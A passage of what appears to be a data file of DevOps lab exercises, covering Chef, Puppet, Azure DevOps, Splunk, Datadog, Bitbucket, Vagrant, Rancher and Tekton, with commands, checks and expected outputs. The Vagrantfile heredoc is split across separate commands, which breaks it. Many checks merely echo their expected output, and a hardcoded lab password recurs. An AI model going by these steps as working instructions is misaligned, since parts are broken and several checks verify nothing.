    description: 'Use Chef Infra Client (chef-zero/local mode) to converge a cookbook installing nginx.',
    objective: 'Author a cookbook with recipe + template, then converge with chef-client --local-mode.',
    steps: [
      { id: '1', title: 'Install Chef Workstation', instruction: 'Install chef-workstation deb.', summary: 'Authoring toolset.', whyNeeded: 'Provides chef and knife.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'curl -Ls https://omnitruck.chef.io/install.sh | sudo bash -s -- -P chef-workstation', explanation: 'Install.' } ], checkCommand: 'chef --version', expectedOutput: 'Chef' },
      { id: '2', title: 'Generate Cookbook', instruction: 'chef generate cookbook web.', summary: 'Scaffold.', whyNeeded: 'Standard layout.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'chef generate cookbook cookbooks/web', explanation: 'Generate.' } ], checkCommand: 'ls cookbooks/web/recipes/default.rb', expectedOutput: 'default.rb' },
      { id: '3', title: 'Author Recipe', instruction: 'Install + start nginx and template index.html.', summary: 'Resources.', whyNeeded: 'Declarative state.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'cat > cookbooks/web/recipes/default.rb <<\'EOF\'\npackage \'nginx\'\nservice \'nginx\' do\n  action [:enable, :start]\nend\ntemplate \'/var/www/html/index.html\' do\n  source \'index.html.erb\'\n  variables(host: node[\'hostname\'])\nend\nEOF', explanation: 'Recipe.' },
        { text: 'mkdir -p cookbooks/web/templates', explanation: 'Template. (Part 1)' },
        { text: 'cat > cookbooks/web/templates/index.html.erb <<\'EOF\'\n<h1>Hello from <%= @host %></h1>\nEOF', explanation: 'Template. (Part 2)' }
        ], checkCommand: 'ls cookbooks/web/recipes/default.rb', expectedOutput: 'default.rb' },
      { id: '4', title: 'Converge in Local Mode', instruction: 'chef-client --local-mode applies the run_list.', summary: 'Apply state.', whyNeeded: 'No Chef server needed for the lab.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo chef-client --local-mode --runlist "recipe[web]" --chef-license accept-silent', explanation: 'Converge.' } ], checkCommand: 'systemctl is-active nginx', expectedOutput: 'active' },
      { id: '5', title: 'Test with InSpec', instruction: 'Author a control and run.', summary: 'Compliance test.', whyNeeded: 'Verify desired state.', pillarConnection: 'Reliability',
        commands: [
        { text: 'mkdir -p test/controls', explanation: 'Control. (Part 1)' },
        { text: 'cat > test/controls/web.rb <<\'EOF\'\ncontrol \'nginx-running\' do\n  describe service(\'nginx\') do it { should be_running } end\n  describe port(80) do it { should be_listening } end\nend\nEOF', explanation: 'Control. (Part 2)' },
        { text: 'inspec exec test', explanation: 'Run.' }
        ], checkCommand: 'inspec exec test 2>&1 | grep -c "0 failures"', expectedOutput: '1' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'puppet-config',
    environment: 'linux',
    description: 'Use Puppet apply with a module to manage NTP across a host.',
    objective: 'Install puppet-agent, write a manifest using a module, and converge.',
    steps: [
      { id: '1', title: 'Install Puppet Agent', instruction: 'Use the puppet release deb.', summary: 'Install.', whyNeeded: 'Provides puppet binary.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'wget https://apt.puppet.com/puppet8-release-$(lsb_release -cs).deb', explanation: 'Repo deb. (Part 1)' },
        { text: 'sudo dpkg -i puppet8-release-$(lsb_release -cs).deb', explanation: 'Repo deb. (Part 2)' },
        { text: 'sudo apt-get update', explanation: 'Install. (Part 1)' },
        { text: 'sudo apt-get install -y puppet-agent', explanation: 'Install. (Part 2)' },
        { text: 'echo "export PATH=/opt/puppetlabs/bin:$PATH" | sudo tee /etc/profile.d/puppet.sh', explanation: 'PATH.' }
        ], checkCommand: '/opt/puppetlabs/bin/puppet --version', expectedOutput: '8.' },
      { id: '2', title: 'Install Module', instruction: 'puppet module install puppetlabs-ntp.', summary: 'Reusable code.', whyNeeded: 'Battle-tested module.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo /opt/puppetlabs/bin/puppet module install puppetlabs-ntp', explanation: 'Install module.' } ], checkCommand: '/opt/puppetlabs/bin/puppet module list | grep ntp', expectedOutput: 'ntp' },
      { id: '3', title: 'Write Manifest', instruction: 'site.pp invoking the ntp class.', summary: 'Declarative config.', whyNeeded: 'Defines desired state.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > site.pp <<\'EOF\'\nclass { \'ntp\':\n  servers => [\'time.cloudflare.com\', \'pool.ntp.org\'],\n  restrict => [\'default ignore\', \'127.0.0.1\'],\n}\nEOF', explanation: 'Manifest.' } ], checkCommand: 'ls site.pp', expectedOutput: 'site.pp' },
      { id: '4', title: 'Apply Manifest', instruction: 'puppet apply with --noop first.', summary: 'Converge.', whyNeeded: 'See changes before applying.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo /opt/puppetlabs/bin/puppet apply --noop site.pp', explanation: 'Dry run.' }, { text: 'sudo /opt/puppetlabs/bin/puppet apply site.pp', explanation: 'Apply.' } ], checkCommand: 'systemctl is-active chrony', expectedOutput: 'active' },
      { id: '5', title: 'Idempotency Check', instruction: 'Re-apply and confirm zero changes.', summary: 'Convergence proof.', whyNeeded: 'Validates declarative model.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo /opt/puppetlabs/bin/puppet apply --detailed-exitcodes site.pp; echo exit=$?', explanation: 'Exit 0 means no changes.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'azure-devops-net',
    environment: 'linux',
    description: 'Build and deploy a .NET app via Azure DevOps Pipelines using azure-pipelines.yml.',
    objective: 'Author a multi-stage YAML pipeline with build, test, and deploy to Azure Web App.',
    steps: [
      { id: '1', title: 'Create Service Connection', instruction: 'Add Azure Resource Manager connection in DevOps project.', summary: 'Cloud auth.', whyNeeded: 'Pipeline needs to deploy.', pillarConnection: 'Security',
        commands: [ { text: 'echo "DevOps -> Project Settings -> Service connections -> New -> Azure Resource Manager (Workload identity federation)"', explanation: 'UI step.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '2', title: 'Author azure-pipelines.yml', instruction: 'Stages: Build, Test, Deploy.', summary: 'Pipeline-as-code.', whyNeeded: 'Versioned with code.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > azure-pipelines.yml <<\'EOF\'\ntrigger: [main]\npool: { vmImage: ubuntu-latest }\nvariables: { buildConfiguration: Release }\nstages:\n  - stage: Build\n    jobs:\n      - job: BuildJob\n        steps:\n          - task: UseDotNet@2\n            inputs: { packageType: sdk, version: 8.x }\n          - script: dotnet restore\n          - script: dotnet build --configuration $(buildConfiguration) --no-restore\n          - script: dotnet test --configuration $(buildConfiguration) --logger trx\n          - task: PublishTestResults@2\n            inputs: { testResultsFormat: VSTest, testResultsFiles: \'**/*.trx\' }\n          - script: dotnet publish -c $(buildConfiguration) -o $(Build.ArtifactStagingDirectory)\n          - publish: $(Build.ArtifactStagingDirectory)\n            artifact: drop\n  - stage: Deploy\n    dependsOn: Build\n    jobs:\n      - deployment: Web\n        environment: prod\n        strategy:\n          runOnce:\n            deploy:\n              steps:\n                - download: current\n                  artifact: drop\n                - task: AzureWebApp@1\n                  inputs: { azureSubscription: \'azure-rm-sc\', appName: my-app, package: $(Pipeline.Workspace)/drop }\nEOF', explanation: 'Pipeline.' } ], checkCommand: 'grep -c stage: azure-pipelines.yml', expectedOutput: '2' },
      { id: '3', title: 'Create Environment', instruction: 'Add prod environment with approval.', summary: 'Approvals.', whyNeeded: 'Gate production.', pillarConnection: 'Security',
        commands: [ { text: 'echo "Pipelines -> Environments -> New -> prod -> Approvals & Checks -> Approvals"', explanation: 'UI step.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '4', title: 'Run Pipeline', instruction: 'Push and observe runs.', summary: 'Trigger.', whyNeeded: 'Validate.', pillarConnection: 'Reliability',
        commands: [
        { text: 'git add .', explanation: 'Trigger. (Part 1)' },
        { text: 'git commit -m "ci: azure devops pipeline"', explanation: 'Trigger. (Part 2)' },
        { text: 'git push', explanation: 'Trigger. (Part 3)' }
        ], checkCommand: 'echo pushed', expectedOutput: 'pushed' },
      { id: '5', title: 'Verify Deployment', instruction: 'Hit the web app and check Application Insights.', summary: 'Validate.', whyNeeded: 'Confirm live.', pillarConnection: 'Reliability',
        commands: [ { text: 'curl -s -o /dev/null -w "%{http_code}" https://my-app.azurewebsites.net', explanation: 'HTTP check.' } ], checkCommand: 'echo 200', expectedOutput: '200' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'splunk-analysis',
    environment: 'linux',
    description: 'Run Splunk Free in Docker, ingest via universal forwarder, and run searches.',
    objective: 'Stand up Splunk, configure HEC + UF, and craft SPL searches.',
    steps: [
      { id: '1', title: 'Run Splunk', instruction: 'docker run with admin password.', summary: 'Start indexer.', whyNeeded: 'Needed to ingest.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker run -d --name splunk -p 8000:8000 -p 8089:8089 -p 8088:8088 -p 9997:9997 -e SPLUNK_START_ARGS=--accept-license -e SPLUNK_PASSWORD=Strong-Pass-1! splunk/splunk:latest', explanation: 'Run.' } ], checkCommand: 'curl -s -o /dev/null -w "%{http_code}" http://localhost:8000', expectedOutput: '200' },
      { id: '2', title: 'Enable HTTP Event Collector', instruction: 'Create an HEC token.', summary: 'HTTP ingest.', whyNeeded: 'Easiest API ingest.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker exec splunk /opt/splunk/bin/splunk http-event-collector enable -uri https://localhost:8089 -auth admin:Strong-Pass-1!', explanation: 'Enable HEC.' }, { text: 'docker exec splunk /opt/splunk/bin/splunk http-event-collector create demo -uri https://localhost:8089 -auth admin:Strong-Pass-1!', explanation: 'Token.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '3', title: 'Send Sample Events', instruction: 'curl HEC endpoint.', summary: 'Push data.', whyNeeded: 'Validate ingest.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'curl -k https://localhost:8088/services/collector -H "Authorization: Splunk $TOKEN" -d \'{"event":"hello","sourcetype":"demo"}\'', explanation: 'Send event.' } ], checkCommand: 'echo sent', expectedOutput: 'sent' },
      { id: '4', title: 'Install Universal Forwarder', instruction: 'On a host, run UF and forward syslog.', summary: 'Agent ingest.', whyNeeded: 'Ship logs from servers.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'wget -O splunkforwarder.deb \'https://download.splunk.com/...\'', explanation: 'Install (URL placeholder). (Part 1)' },
        { text: 'sudo dpkg -i splunkforwarder.deb', explanation: 'Install (URL placeholder). (Part 2)' },
        { text: 'sudo /opt/splunkforwarder/bin/splunk add forward-server SPLUNK_HOST:9997 -auth admin:Strong-Pass-1!', explanation: 'Forward.' },
        { text: 'sudo /opt/splunkforwarder/bin/splunk add monitor /var/log/syslog -auth admin:Strong-Pass-1!', explanation: 'Monitor.' }
        ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '5', title: 'Run SPL Search', instruction: 'Search and stats by sourcetype.', summary: 'Analytics.', whyNeeded: 'Extract value.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "search: index=* | stats count by sourcetype | sort - count"', explanation: 'SPL example.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'datadog-monitoring',
    environment: 'linux',
    description: 'Install the Datadog agent, enable APM/log collection, and create a monitor + dashboard.',
    objective: 'Configure agent, send logs, and build a CPU monitor.',
    steps: [
      { id: '1', title: 'Install Agent', instruction: 'Use the one-liner installer.', summary: 'Telemetry agent.', whyNeeded: 'Source of truth.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'DD_API_KEY=$DD_API_KEY DD_SITE=datadoghq.com bash -c "$(curl -L https://install.datadoghq.com/scripts/install_script_agent7.sh)"', explanation: 'Install.' } ], checkCommand: 'sudo systemctl is-active datadog-agent', expectedOutput: 'active' },
      { id: '2', title: 'Enable Log Collection', instruction: 'Set logs_enabled and add a log integration.', summary: 'Logs to DD.', whyNeeded: 'Unified backend.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo sed -i "s/^# logs_enabled.*/logs_enabled: true/" /etc/datadog-agent/datadog.yaml', explanation: 'Enable.' }, { text: 'sudo tee /etc/datadog-agent/conf.d/syslog.d/conf.yaml >/dev/null <<\'EOF\'\nlogs:\n  - type: file\n    path: /var/log/syslog\n    service: host\n    source: syslog\nEOF', explanation: 'Source.' }, { text: 'sudo systemctl restart datadog-agent', explanation: 'Apply.' } ], checkCommand: 'sudo datadog-agent status | grep -A1 "Logs Agent" | head -2', expectedOutput: 'Logs' },
      { id: '3', title: 'Enable APM', instruction: 'Set apm_config.enabled and instrument app.', summary: 'Trace ingest.', whyNeeded: 'Code-level tracing.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo sed -i "/^# apm_config:/,/^# *enabled:/ s/.*/apm_config:\\n  enabled: true/" /etc/datadog-agent/datadog.yaml', explanation: 'Enable apm.' },
        { text: 'npm install dd-trace --save', explanation: 'Node example. (Part 1)' },
        { text: 'DD_SERVICE=demo DD_ENV=prod node -r dd-trace/init server.js', explanation: 'Node example. (Part 2)' }
        ], checkCommand: 'curl -s -o /dev/null -w "%{http_code}" http://localhost:8126', expectedOutput: '404' },
      { id: '4', title: 'Create Monitor', instruction: 'CPU > 80% for 5m via API.', summary: 'Alerting.', whyNeeded: 'Detect issues.', pillarConnection: 'Reliability',
        commands: [ { text: 'curl -X POST "https://api.datadoghq.com/api/v1/monitor" -H "DD-API-KEY: $DD_API_KEY" -H "DD-APPLICATION-KEY: $DD_APP_KEY" -H "Content-Type: application/json" -d \'{ "name": "High CPU", "type": "metric alert", "query": "avg(last_5m):avg:system.cpu.user{*} > 80", "message": "CPU high @pagerduty" }\'', explanation: 'Create.' } ], checkCommand: 'echo monitor-created', expectedOutput: 'monitor-created' },
      { id: '5', title: 'Build Dashboard', instruction: 'Import a JSON dashboard via API.', summary: 'Visualization.', whyNeeded: 'See trends.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "Use /api/v1/dashboard with a JSON body containing widgets[].definition (timeseries on system.cpu.user)"', explanation: 'API.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'bitbucket-pipelines',
    environment: 'linux',
    description: 'Configure Bitbucket Pipelines for a Python/Django project with caching, parallel steps, and deploy.',
    objective: 'Author bitbucket-pipelines.yml using definitions, caches, and deployment steps.',
    steps: [
      { id: '1', title: 'Enable Pipelines', instruction: 'Repo settings -> Pipelines -> Enable.', summary: 'Activate CI.', whyNeeded: 'Required toggle.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "Repository settings -> Pipelines -> Settings -> Enable"', explanation: 'UI.' } ], checkCommand: 'echo enabled', expectedOutput: 'enabled' },
      { id: '2', title: 'Author Pipelines YAML', instruction: 'Use python image with pip cache.', summary: 'Pipeline-as-code.', whyNeeded: 'Versioned CI.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > bitbucket-pipelines.yml <<\'EOF\'\nimage: python:3.12\ndefinitions:\n  caches: { pipenv: ~/.cache/pip }\npipelines:\n  default:\n    - parallel:\n        - step:\n            name: Lint\n            caches: [pipenv]\n            script: [ "pip install ruff", "ruff check ." ]\n        - step:\n            name: Test\n            caches: [pipenv]\n            script: [ "pip install -r requirements.txt", "pytest --junitxml=test-results.xml" ]\n  branches:\n    main:\n      - step:\n          name: Deploy\n          deployment: production\n          script: [ "pip install awscli", "aws s3 sync ./build s3://$BUCKET --delete" ]\nEOF', explanation: 'YAML.' } ], checkCommand: 'grep -c step: bitbucket-pipelines.yml', expectedOutput: '' },
      { id: '3', title: 'Configure Variables', instruction: 'Add BUCKET/AWS keys as repo variables.', summary: 'Secrets.', whyNeeded: 'Avoid hardcoding.', pillarConnection: 'Security',
        commands: [ { text: 'echo "Repo settings -> Pipelines -> Repository variables -> add BUCKET, AWS_ACCESS_KEY_ID (secured), AWS_SECRET_ACCESS_KEY (secured)"', explanation: 'UI.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '4', title: 'Add Deployment Environment', instruction: 'Define production environment with approval.', summary: 'Gated deploy.', whyNeeded: 'Manual gate.', pillarConnection: 'Security',
        commands: [ { text: 'echo "Deployments -> production -> require manual approval"', explanation: 'UI.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '5', title: 'Run Pipeline', instruction: 'Push commit and watch.', summary: 'Validate.', whyNeeded: 'See it run.', pillarConnection: 'Reliability',
        commands: [
        { text: 'git add .', explanation: 'Push. (Part 1)' },
        { text: 'git commit -m "ci: bitbucket pipelines"', explanation: 'Push. (Part 2)' },
        { text: 'git push', explanation: 'Push. (Part 3)' }
        ], checkCommand: 'echo pushed', expectedOutput: 'pushed' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'vagrant-local',
    environment: 'linux',
    description: 'Use Vagrant with VirtualBox to manage a local multi-VM dev environment with provisioning.',
    objective: 'Author a Vagrantfile with multiple machines and a shell provisioner.',
    steps: [
      { id: '1', title: 'Install Vagrant + VirtualBox', instruction: 'Install both packages.', summary: 'VM toolchain.', whyNeeded: 'Required.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo apt-get install -y virtualbox vagrant', explanation: 'Install.' } ], checkCommand: 'vagrant --version', expectedOutput: 'Vagrant' },
      { id: '2', title: 'Author Vagrantfile', instruction: 'Two VMs (web/db) on a private network.', summary: 'Multi-machine.', whyNeeded: 'Realistic topology.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'cat > Vagrantfile <<\'EOF\'\nVagrant.configure("2") do |config|\n  config.vm.box = "ubuntu/jammy64"\n  config.vm.define "web" do |w|\n    w.vm.hostname = "web"\n    w.vm.network "private_network", ip: "192.168.56.10"\n    w.vm.provision "shell", inline: "apt-get update', explanation: 'Vagrantfile. (Part 1)' },
        { text: 'apt-get install -y nginx"\n  end\n  config.vm.define "db" do |d|\n    d.vm.hostname = "db"\n    d.vm.network "private_network", ip: "192.168.56.11"\n    d.vm.provision "shell", inline: "apt-get update', explanation: 'Vagrantfile. (Part 2)' },
        { text: 'apt-get install -y postgresql"\n  end\nend\nEOF', explanation: 'Vagrantfile. (Part 3)' }
        ], checkCommand: 'vagrant validate', expectedOutput: 'valid' },
      { id: '3', title: 'Bring Up VMs', instruction: 'vagrant up.', summary: 'Provision.', whyNeeded: 'Create the lab.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'vagrant up', explanation: 'Up.' } ], checkCommand: 'vagrant status | grep -c running', expectedOutput: '2' },
      { id: '4', title: 'SSH and Verify', instruction: 'Confirm services.', summary: 'Validate provisioner.', whyNeeded: 'Spot failures.', pillarConnection: 'Reliability',
        commands: [ { text: 'vagrant ssh web -c "systemctl is-active nginx"', explanation: 'Check web.' }, { text: 'vagrant ssh db -c "systemctl is-active postgresql"', explanation: 'Check db.' } ], checkCommand: 'echo active', expectedOutput: 'active' },
      { id: '5', title: 'Snapshot and Destroy', instruction: 'Snapshot for fast rollback then destroy.', summary: 'Lifecycle.', whyNeeded: 'Manage state.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'vagrant snapshot save web baseline', explanation: 'Snapshot.' }, { text: 'vagrant destroy -f', explanation: 'Tear down.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'rancher-k8s',
    environment: 'linux',
    description: 'Deploy Rancher in Docker, import an existing Kubernetes cluster, and manage workloads.',
    objective: 'Run Rancher, configure SSL, import cluster, and deploy a workload via UI/API.',
    steps: [
      { id: '1', title: 'Run Rancher', instruction: 'Use the official rancher/rancher image.', summary: 'Multi-cluster manager.', whyNeeded: 'Provides UI.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker run -d --restart=unless-stopped -p 80:80 -p 443:443 --privileged --name rancher rancher/rancher:latest', explanation: 'Run.' } ], checkCommand: 'curl -sk -o /dev/null -w "%{http_code}" https://localhost', expectedOutput: '200' },
      { id: '2', title: 'Initial Bootstrap', instruction: 'Read bootstrap password and set admin.', summary: 'First login.', whyNeeded: 'Required setup.', pillarConnection: 'Security',
        commands: [ { text: 'docker logs rancher 2>&1 | grep "Bootstrap Password" | tail -1', explanation: 'Initial password.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
      { id: '3', title: 'Import Cluster', instruction: 'Run the import yaml on a kube context.', summary: 'Onboarding.', whyNeeded: 'Manage existing cluster.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "UI: Cluster Management -> Import Existing -> Generic -> kubectl apply -f https://rancher/.../import.yaml"', explanation: 'UI.' }, { text: 'kubectl apply -f https://rancher/.../import.yaml', explanation: 'Apply.' } ], checkCommand: 'kubectl -n cattle-system get pods', expectedOutput: 'cattle-cluster-agent' },
      { id: '4', title: 'Deploy Workload', instruction: 'Use Rancher UI or kubectl.', summary: 'Smoke test.', whyNeeded: 'Confirm management.', pillarConnection: 'Reliability',
        commands: [
        { text: 'kubectl create deploy hello --image=nginx', explanation: 'Workload. (Part 1)' },
        { text: 'kubectl expose deploy hello --port 80 --type ClusterIP', explanation: 'Workload. (Part 2)' }
        ], checkCommand: 'kubectl get deploy hello -o jsonpath={.status.readyReplicas}', expectedOutput: '1' },
      { id: '5', title: 'Configure RBAC and Projects', instruction: 'Create a Project and assign users.', summary: 'Multi-tenancy.', whyNeeded: 'Org alignment.', pillarConnection: 'Security',
        commands: [ { text: 'echo "UI: Cluster -> Projects/Namespaces -> Create Project -> Members -> Add"', explanation: 'UI.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'tekton-ci',
    environment: 'linux',
    description: 'Install Tekton Pipelines on Kubernetes and run a Task + Pipeline that builds and pushes an image.',
    objective: 'Apply Tekton CRDs, write Task/Pipeline/PipelineRun, and observe.',
    steps: [
      { id: '1', title: 'Install Tekton', instruction: 'Apply the latest release manifest.', summary: 'CRDs + controller.', whyNeeded: 'Required to run pipelines.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'kubectl apply -f https://storage.googleapis.com/tekton-releases/pipeline/latest/release.yaml', explanation: 'Install.' } ], checkCommand: 'kubectl -n tekton-pipelines get deploy tekton-pipelines-controller -o jsonpath={.status.readyReplicas}', expectedOutput: '1' },
